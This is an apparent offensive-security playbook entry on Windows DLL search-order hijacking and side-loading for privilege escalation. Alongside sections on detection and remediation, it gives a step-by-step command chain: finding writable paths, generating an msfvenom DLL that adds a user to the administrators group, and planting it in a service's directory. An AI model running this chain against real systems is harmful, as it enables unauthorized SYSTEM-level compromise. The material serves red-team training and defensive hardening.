---
id: PE-DLL-HIJACK
title: "Windows DLL Search-Order Hijacking & Side-Loading"
category: privilege-escalation
attack: ["T1574.001"]
platforms: ["windows"]
tags: ["dll-hijacking", "search-order", "sideloading", "sysmon", "writable-path"]
tools: ["procmon", "accesschk", "msfvenom", "powerup", "spartacus"]
risk: medium
---
# Windows DLL Search-Order Hijacking & Side-Loading

> **ATT&CK:** T1574.001 · **Category:** Privilege Escalation · **Platforms:** windows · **OPSEC risk:** medium

## Overview

Windows resolves unqualified DLL imports using a defined search order that includes the application's own directory and, in some configurations, the current directory and writable PATH entries. When a privileged process (often a service running as SYSTEM) loads a DLL that is missing or resolvable from a user-writable location, an attacker can plant a malicious DLL with the expected name to execute code in that process's security context. DLL side-loading is the signed-EXE variant where a legitimate binary loads an attacker DLL placed alongside it (both map to ATT&CK T1574.001, which merged the former DLL Side-Loading sub-technique in ATT&CK v16).

## Commands

```bash
# Check whether a standard user can write to a privileged app/service's install or load-path directory (Sysinternals accesschk).
accesschk.exe -accepteula -wvu "C:\Program Files\<APP>"
# Use Process Monitor to find DLLs a privileged process tries to load but cannot find - prime hijack candidates.
procmon.exe  (filter: Result is 'NAME NOT FOUND'  AND  Path ends with '.dll')
# PowerUp automates discovery of hijackable processes and user-writable %PATH% directories.
powershell -ep bypass -c "Import-Module .\PowerUp.ps1; Find-ProcessDLLHijack; Find-PathDLLHijack"
# Generate a payload DLL named exactly as the missing/hijackable module. A proper proxy/forwarding DLL keeps the host app functional.
msfvenom -p windows/x64/exec CMD="cmd.exe /c net localgroup administrators <USER> /add" -f dll -o <MISSING_DLL_NAME>.dll
# Drop the DLL into the writable search-path directory and restart the SYSTEM service to force the load (or wait for a reboot).
copy <MISSING_DLL_NAME>.dll "C:\Program Files\<APP>\<MISSING_DLL_NAME>.dll" & sc stop <SERVICE> & sc start <SERVICE>
# Automate Procmon-based DLL-hijack discovery and auto-generate proxy DLL stubs.
Spartacus.exe --mode dll --procmon C:\path\procmon.exe --pml out.pml --csv out.csv
```

## Detection & OPSEC

Sysmon Event ID 7 (Image/DLL Loaded) exposes the hijack directly - an unsigned or unexpectedly-pathed module loaded by a system process is a strong IOC; combine with Event ID 11 (FileCreate) for the dropped .dll and Event ID 1 (ProcessCreate) for any child process. Writing into Program Files or system paths generates file-creation telemetry, and the service restart is logged in the System event log (7036 state change, 7045 for new service installs). EDR flags DLLs loaded from user-writable directories and unusual load chains. Medium noise: stealthier than binary replacement, but the new on-disk DLL plus an unsigned-module load are readily detectable where Sysmon EID 7 and application-control telemetry are collected.

## Remediation

Fix directory ACLs so standard users cannot write to application install directories or any directory on a privileged process's search path. Developers should call LoadLibraryEx with LOAD_LIBRARY_SEARCH_SYSTEM32 / use SetDefaultDllDirectories, specify fully-qualified DLL paths, keep SafeDllSearchMode enabled, and set CWDIllegalInDllSearch to remove the current directory from the search order. Sign and validate DLLs, and enforce application control (WDAC or AppLocker DLL rules) to block unsigned/untrusted modules. Hunt with Sysmon EID 7 for unsigned modules loaded by SYSTEM/service processes from non-standard paths.

## References

- https://attack.mitre.org/techniques/T1574/001/
- https://learn.microsoft.com/en-us/windows/win32/dlls/dynamic-link-library-security
- https://book.hacktricks.wiki/en/windows-hardening/windows-local-privilege-escalation/dll-hijacking/index.html

